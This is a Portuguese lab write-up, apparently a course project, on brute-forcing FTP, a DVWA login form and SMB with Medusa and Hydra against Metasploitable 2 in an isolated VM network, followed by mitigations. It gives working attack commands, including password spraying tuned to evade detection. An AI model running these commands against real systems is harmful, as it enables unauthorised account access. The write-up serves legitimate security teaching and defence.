# 🔐 Ataques de Força Bruta com Medusa e Kali Linux

> Projeto prático de laboratório desenvolvido para o desafio da **DIO (Digital Innovation One)**: simulação de ataques de força bruta em ambientes controlados e vulneráveis, com foco em **auditoria de segurança**, **documentação técnica** e **medidas de mitigação**.

![Kali](https://img.shields.io/badge/Kali%20Linux-557C94?style=for-the-badge&logo=kalilinux&logoColor=white)
![Medusa](https://img.shields.io/badge/Medusa-Brute%20Force-red?style=for-the-badge)
![VirtualBox](https://img.shields.io/badge/VirtualBox-183A61?style=for-the-badge&logo=virtualbox&logoColor=white)
![Status](https://img.shields.io/badge/ambiente-laboratório%20controlado-green?style=for-the-badge)

---

## ⚠️ Aviso Legal (Disclaimer)

> **ESTE MATERIAL É EXCLUSIVAMENTE EDUCACIONAL.**
>
> Todas as técnicas aqui documentadas foram executadas em um **ambiente de laboratório isolado**, composto por máquinas virtuais em **rede interna (host-only)**, utilizando alvos **propositalmente vulneráveis** (Metasploitable 2 e DVWA), criados justamente para fins de estudo.
>
> **Nunca** utilize estas técnicas contra sistemas, redes ou serviços para os quais você **não tenha autorização formal e por escrito**. Ataques de força bruta contra alvos reais sem consentimento são **crime** (no Brasil, enquadrado na Lei nº 12.737/2012 — "Lei Carolina Dieckmann" — e no Marco Civil da Internet).
>
> O objetivo é **entender como o ataque funciona para saber como se defender dele**.

---

## 📑 Índice

1. [Introdução](#-1-introdução)
2. [Objetivos de Aprendizagem](#-2-objetivos-de-aprendizagem)
3. [Conceito: O que é Força Bruta?](#-3-conceito-o-que-é-força-bruta)
4. [Arquitetura do Laboratório](#-4-arquitetura-do-laboratório)
5. [Ferramentas Utilizadas](#-5-ferramentas-utilizadas)
6. [Fase 0 — Reconhecimento com Nmap](#-fase-0--reconhecimento-com-nmap)
7. [Cenário 1 — Força Bruta em FTP](#-cenário-1--força-bruta-em-ftp)
8. [Cenário 2 — Força Bruta em Formulário Web (DVWA)](#-cenário-2--força-bruta-em-formulário-web-dvwa)
9. [Cenário 3 — Password Spraying em SMB](#-cenário-3--password-spraying-em-smb)
10. [Validação dos Acessos](#-validação-dos-acessos)
11. [Medidas de Mitigação](#-medidas-de-mitigação)
12. [Reflexões e Aprendizados](#-reflexões-e-aprendizados)
13. [Referências](#-referências)

---

## 🎯 1. Introdução

O **ataque de força bruta** (*brute force*) é uma das técnicas mais antigas e conhecidas em segurança da informação. A ideia é simples: tentar **todas as combinações possíveis** de usuário e senha até acertar. Apesar de "rústico", continua extremamente eficaz contra sistemas que utilizam **senhas fracas**, **credenciais padrão** ou que **não implementam controles de bloqueio**.

Neste projeto, utilizei o **Medusa** — um *brute-forcer* paralelo, modular e rápido, nativo do **Kali Linux** — para simular três cenários de ataque diferentes contra um ambiente de laboratório, documentando cada passo e, principalmente, **como mitigar cada tipo de ataque**.

---

## 🧠 2. Objetivos de Aprendizagem

Ao final deste projeto, consolidei a capacidade de:

- ✅ Compreender ataques de força bruta em diferentes serviços (**FTP, Web, SMB**);
- ✅ Utilizar o **Kali Linux** e o **Medusa** para auditoria de segurança em ambiente controlado;
- ✅ Realizar **reconhecimento** de serviços com o **Nmap**;
- ✅ Documentar processos técnicos de forma clara e estruturada;
- ✅ Reconhecer vulnerabilidades comuns e propor **medidas de mitigação**;
- ✅ Utilizar o **GitHub** como portfólio técnico.

---

## 💡 3. Conceito: O que é Força Bruta?

| Tipo de Ataque | Descrição |
|---|---|
| **Força Bruta Pura** | Testa todas as combinações possíveis de caracteres. Lento, mas garante o resultado se houver tempo infinito. |
| **Ataque de Dicionário** | Usa uma lista pré-definida de senhas comuns (*wordlist*). Muito mais rápido e eficaz na prática. |
| **Credential Stuffing** | Reutiliza credenciais vazadas de outros serviços. |
| **Password Spraying** | Testa **poucas senhas** (geralmente as mais comuns) contra **muitos usuários**. Evita o bloqueio de conta, pois cada conta recebe poucas tentativas. |

> 💬 **Por que o Medusa?** Ele é *multi-threaded* (testa várias conexões em paralelo), modular (suporta FTP, SSH, HTTP, SMB, MySQL, RDP, etc.) e foi projetado para ser rápido e flexível.

---

## 🏗️ 4. Arquitetura do Laboratório

O ambiente foi montado no **VirtualBox** com duas máquinas virtuais em uma **rede interna isolada (Host-Only)**, garantindo que nenhum tráfego vaze para a internet ou para a rede real.

```
┌─────────────────────────────────────────────────────────────┐
│                  VirtualBox — Rede Host-Only                  │
│                     (vboxnet0 / 192.168.56.0/24)              │
│                                                               │
│   ┌───────────────────────┐        ┌───────────────────────┐ │
│   │   ATACANTE             │        │   ALVO                 │ │
│   │   Kali Linux           │───────▶│   Metasploitable 2     │ │
│   │   192.168.56.101       │        │   192.168.56.102       │ │
│   │                        │        │                        │ │
│   │   • Medusa             │        │   • FTP  (porta 21)    │ │
│   │   • Nmap               │        │   • SMB  (porta 445)   │ │
│   │   • DVWA (opcional)    │        │   • DVWA (porta 80)    │ │
│   └───────────────────────┘        └───────────────────────┘ │
└─────────────────────────────────────────────────────────────┘
```

### Configuração das VMs

| Parâmetro | Kali Linux (Atacante) | Metasploitable 2 (Alvo) |
|---|---|---|
| **Função** | Executar os ataques | Receber os ataques |
| **IP (exemplo)** | `192.168.56.101` | `192.168.56.102` |
| **Adaptador de Rede** | Host-Only (`vboxnet0`) | Host-Only (`vboxnet0`) |
| **Credenciais padrão** | `kali` / `kali` | `msfadmin` / `msfadmin` |

> 📌 **Dica:** Use o adaptador **Host-Only** (ou **Rede Interna**) em **AMBAS** as VMs. Nunca deixe o Metasploitable 2 em modo *Bridge*, pois ele é propositalmente vulnerável e exporia sua rede real.

### Passos resumidos de configuração

1. Baixe o **Kali Linux** (imagem para VirtualBox) em [kali.org](https://www.kali.org/get-kali/).
2. Baixe o **Metasploitable 2** em [SourceForge](https://sourceforge.net/projects/metasploitable/).
3. No VirtualBox: **Arquivo → Ferramentas → Gerenciador de Rede** → crie/ative uma rede **Host-Only** (`vboxnet0`).
4. Em cada VM: **Configurações → Rede → Adaptador 1 → "Placa de rede somente Hospedeiro"**.
5. Inicie as duas VMs e valide a conectividade:

```bash
# No Kali, descubra os IPs e teste o alcance do alvo
ip a
ping -c 3 192.168.56.102
```

---

## 🧰 5. Ferramentas Utilizadas

| Ferramenta | Função | Já vem no Kali? |
|---|---|---|
| **Medusa** | Ataque de força bruta paralelo | ✅ Sim |
| **Nmap** | Varredura de portas e enumeração de serviços | ✅ Sim |
| **enum4linux** | Enumeração de usuários/compartilhamentos SMB | ✅ Sim |
| **DVWA** | Aplicação web vulnerável para teste de formulário | Via Metasploitable/Docker |
| **Hydra** | Alternativa ao Medusa (comparação) | ✅ Sim |

### Verificando o Medusa

```bash
medusa -h          # exibe a ajuda
medusa -d          # lista todos os módulos disponíveis (ftp, http, smbnt, ssh...)
medusa -V          # mostra a versão
```

**Sintaxe geral do Medusa:**

```bash
medusa -h <alvo> -u <usuário> -P <wordlist_senhas> -M <módulo> [opções]
```

| Flag | Significado |
|---|---|
| `-h` | Host/IP alvo (`-H` para arquivo com vários alvos) |
| `-u` | Um único usuário (`-U` para arquivo de usuários) |
| `-p` | Uma única senha (`-P` para arquivo de senhas) |
| `-M` | Módulo/serviço (ftp, http, smbnt...) |
| `-t` | Número de threads (conexões paralelas) |
| `-n` | Porta customizada |
| `-f` | Para no primeiro login válido encontrado (por host) |
| `-O` | Arquivo de log de saída |
| `-v` | Nível de verbosidade |

---

## 🔍 Fase 0 — Reconhecimento com Nmap

Antes de qualquer ataque, é fundamental **saber o que está rodando no alvo**. Um bom pentest começa sempre pelo reconhecimento.

```bash
# Varredura completa de portas e serviços com detecção de versão
nmap -sV -p- 192.168.56.102 -oN images/nmap_scan.txt
```

**Saída esperada (resumida) no Metasploitable 2:**

```
PORT     STATE SERVICE     VERSION
21/tcp   open  ftp         vsftpd 2.3.4
22/tcp   open  ssh         OpenSSH 4.7p1
80/tcp   open  http        Apache httpd 2.2.8
139/tcp  open  netbios-ssn Samba smbd 3.X - 4.X
445/tcp  open  netbios-ssn Samba smbd 3.X - 4.X
3306/tcp open  mysql       MySQL 5.0.51a
```

> 💡 Identificamos **FTP (21)**, **SMB (139/445)** e **HTTP (80)** — exatamente os três serviços que vamos atacar.

---

## 🎯 Cenário 1 — Força Bruta em FTP

O **FTP** transmite credenciais em **texto puro** e, no Metasploitable 2, aceita conexões com senhas fracas. É o alvo perfeito para o primeiro teste.

### Comando

```bash
medusa -h 192.168.56.102 \
       -U wordlists/usuarios.txt \
       -P wordlists/senhas.txt \
       -M ftp \
       -t 4 \
       -f \
       -O images/resultado_ftp.txt
```

### Explicação de cada parâmetro

| Parte | O que faz |
|---|---|
| `-h 192.168.56.102` | Define o alvo |
| `-U wordlists/usuarios.txt` | Lista de usuários a testar |
| `-P wordlists/senhas.txt` | Lista de senhas a testar |
| `-M ftp` | Usa o módulo de FTP |
| `-t 4` | 4 tentativas em paralelo |
| `-f` | Para assim que achar um login válido |
| `-O` | Salva o resultado em arquivo |

### Saída esperada

```
ACCOUNT CHECK: [ftp] Host: 192.168.56.102 User: msfadmin Password: msfadmin [SUCCESS]
```

✅ **Credencial descoberta:** `msfadmin : msfadmin`

---

## 🌐 Cenário 2 — Força Bruta em Formulário Web (DVWA)

O **DVWA** (*Damn Vulnerable Web Application*) possui uma página de login que podemos atacar via módulo **HTTP** do Medusa. Este é o cenário mais complexo, pois precisamos entender a **requisição HTTP** do formulário.

### Passo 1 — Preparar o DVWA

- Acesse o DVWA pelo navegador do Kali: `http://192.168.56.102/dvwa`
- Login inicial: `admin` / `password`
- Defina o nível de segurança (**DVWA Security**) como **Low** para o teste.

### Passo 2 — Capturar os parâmetros do formulário

Inspecione o formulário de login (via *DevTools* ou *Burp Suite*). Em nível **Low**, o login usa o método **GET** com os campos `username`, `password` e `Login`. É necessário também capturar o **cookie de sessão** (`PHPSESSID`).

### Passo 3 — Montar o ataque

```bash
medusa -h 192.168.56.102 \
       -u admin \
       -P wordlists/senhas.txt \
       -M web-form \
       -m FORM:"/dvwa/vulnerabilities/brute/index.php" \
       -m FORM-DATA:"GET?username=admin&password=&Login=Login" \
       -m DENY-SIGNAL:"Username and/or password incorrect" \
       -m HEADER:"Cookie: security=low; PHPSESSID=SEU_COOKIE_AQUI" \
       -t 2 \
       -O images/resultado_dvwa.txt
```

> 📝 **Nota:** A sintaxe exata do módulo web varia conforme a versão do Medusa. Em muitos cenários, o **Hydra** é mais prático para formulários web. Comando equivalente com Hydra:

```bash
hydra 192.168.56.102 http-get-form \
  "/dvwa/vulnerabilities/brute/index.php:username=^USER^&password=^PASS^&Login=Login:Username and/or password incorrect:H=Cookie: security=low; PHPSESSID=SEU_COOKIE_AQUI" \
  -l admin -P wordlists/senhas.txt
```

### Saída esperada

```
[80][http-get-form] host: 192.168.56.102   login: admin   password: password
```

✅ **Credencial descoberta:** `admin : password`

> 💬 O ponto-chave do ataque web é a **DENY-SIGNAL** (string de erro): o Medusa/Hydra identifica o login correto porque a mensagem *"Username and/or password incorrect"* **deixa de aparecer**.

---

## 📡 Cenário 3 — Password Spraying em SMB

No **password spraying**, invertemos a lógica: em vez de testar muitas senhas contra um usuário, testamos **poucas senhas** contra **muitos usuários**. Isso evita disparar bloqueios por tentativas.

### Passo 1 — Enumeração de usuários (enum4linux)

```bash
enum4linux -U 192.168.56.102 | tee images/enum_usuarios.txt
```

**Saída esperada (usuários descobertos):**

```
user:[games] rid:[0x3f2]
user:[nobody] rid:[0x1f5]
user:[msfadmin] rid:[0xbba]
user:[user] rid:[0xbc9]
user:[service] rid:[0xbca]
```

Salve esses nomes em `wordlists/usuarios.txt`.

### Passo 2 — Password Spraying com Medusa (módulo smbnt)

```bash
# Testa UMA senha comum contra TODOS os usuários enumerados
medusa -h 192.168.56.102 \
       -U wordlists/usuarios.txt \
       -p "msfadmin" \
       -M smbnt \
       -t 1 \
       -O images/resultado_smb.txt
```

> 🔑 O segredo do spraying é o `-p` (senha única) + `-U` (vários usuários), com `-t 1` (uma tentativa por vez) para passar despercebido pelos mecanismos de detecção.

### Saída esperada

```
ACCOUNT CHECK: [smbnt] Host: 192.168.56.102 User: msfadmin Password: msfadmin [SUCCESS]
```

✅ **Credencial válida encontrada via spraying:** `msfadmin : msfadmin`

---

## 🔓 Validação dos Acessos

Descobrir a credencial não é o fim — precisamos **provar que ela funciona**.

### Validar FTP

```bash
ftp 192.168.56.102
# Name: msfadmin
# Password: msfadmin
# ftp> ls   (deve listar os arquivos → acesso confirmado)
```

### Validar SMB

```bash
smbclient -L //192.168.56.102 -U msfadmin
# Digite a senha → deve listar os compartilhamentos
```

### Validar DVWA

Faça login no navegador em `http://192.168.56.102/dvwa` com `admin:password` → a sessão deve ser iniciada com sucesso.

---

## 🛡️ Medidas de Mitigação

A parte mais importante do projeto: **como se defender** de cada ataque.

### Mitigações Gerais (válidas para todos os serviços)

| Medida | Descrição |
|---|---|
| 🔐 **Senhas fortes** | Mínimo de 12 caracteres, com maiúsculas, minúsculas, números e símbolos. Bane senhas comuns. |
| 🚫 **Política de bloqueio (lockout)** | Bloquear a conta após N tentativas falhas (ex.: 5 tentativas → 15 min de bloqueio). |
| ⏱️ **Rate limiting / throttling** | Limitar o número de tentativas por IP por minuto. |
| 🔑 **MFA / 2FA** | Autenticação de múltiplos fatores torna a senha sozinha insuficiente. |
| 👀 **Monitoramento e logs** | Alertar sobre picos de falhas de login (SIEM, fail2ban). |
| 🚷 **Fail2ban** | Bane automaticamente IPs com múltiplas falhas de autenticação. |

### Mitigações por Serviço

#### 🔸 FTP
- **Desativar o FTP** e migrar para **SFTP/FTPS** (transmissão criptografada).
- Desabilitar login anônimo.
- Restringir acesso por IP (firewall).

#### 🔸 Web (DVWA / aplicações)
- Implementar **CAPTCHA** após X tentativas.
- Usar **tokens anti-CSRF** (o DVWA em nível *High* já adiciona isso).
- Adicionar **atraso progressivo** entre tentativas.
- Nunca retornar mensagens de erro que diferenciem "usuário inválido" de "senha inválida".

#### 🔸 SMB
- Desativar **SMBv1** (protocolo legado e inseguro).
- Aplicar política de **lockout de conta** no Active Directory.
- Monitorar **Event ID 4625** (falhas de logon) para detectar spraying.
- Restringir SMB ao perímetro interno (nunca expor a porta 445 à internet).

### Exemplo prático: configurar o Fail2ban para SSH/FTP

```bash
sudo apt install fail2ban -y
sudo cp /etc/fail2ban/jail.conf /etc/fail2ban/jail.local
```

```ini
# /etc/fail2ban/jail.local
[sshd]
enabled  = true
maxretry = 5
bantime  = 900      # 15 minutos de banimento
findtime = 600
```

```bash
sudo systemctl restart fail2ban
sudo fail2ban-client status sshd
```

---

## 💭 Reflexões e Aprendizados

- **Senha fraca é a porta de entrada.** Em todos os três cenários, o que viabilizou o ataque foi o uso de **credenciais padrão/fracas** (`msfadmin:msfadmin`, `admin:password`). Nenhuma ferramenta sofisticada quebra uma senha forte com lockout ativo em tempo hábil.
- **Reconhecimento é metade do trabalho.** Sem o Nmap identificando os serviços e o enum4linux listando os usuários, o ataque seria às cegas.
- **Password spraying é furtivo.** Diferente da força bruta clássica, ele contorna políticas de bloqueio — por isso o monitoramento de logs é tão importante quanto o bloqueio de conta.
- **Defesa em camadas.** Nenhuma mitigação sozinha resolve. A combinação **senha forte + MFA + lockout + monitoramento** é o que realmente protege.
- **A ferramenta é neutra.** O Medusa é usado tanto por atacantes quanto por equipes de *Red Team* para auditar a própria organização. O que define o uso ético é a **autorização**.

---

## 📚 Referências

- [Kali Linux — Site Oficial](https://www.kali.org/)
- [Medusa — Documentação Oficial](http://www.foofus.net/jmk/medusa/medusa.html)
- [DVWA — Damn Vulnerable Web Application](https://github.com/digininja/DVWA)
- [Metasploitable 2 — SourceForge](https://sourceforge.net/projects/metasploitable/)
- [Nmap — Manual Oficial](https://nmap.org/book/)
- [OWASP — Brute Force Attack](https://owasp.org/www-community/attacks/Brute_force_attack)
- [OWASP — Credential Stuffing Prevention](https://cheatsheetseries.owasp.org/cheatsheets/Credential_Stuffing_Prevention_Cheat_Sheet.html)

---

<div align="center">

**Desenvolvido como parte do desafio de projeto da [DIO](https://www.dio.me/) 🚀**

*"Conhecer o ataque é o primeiro passo para a defesa."*

</div>
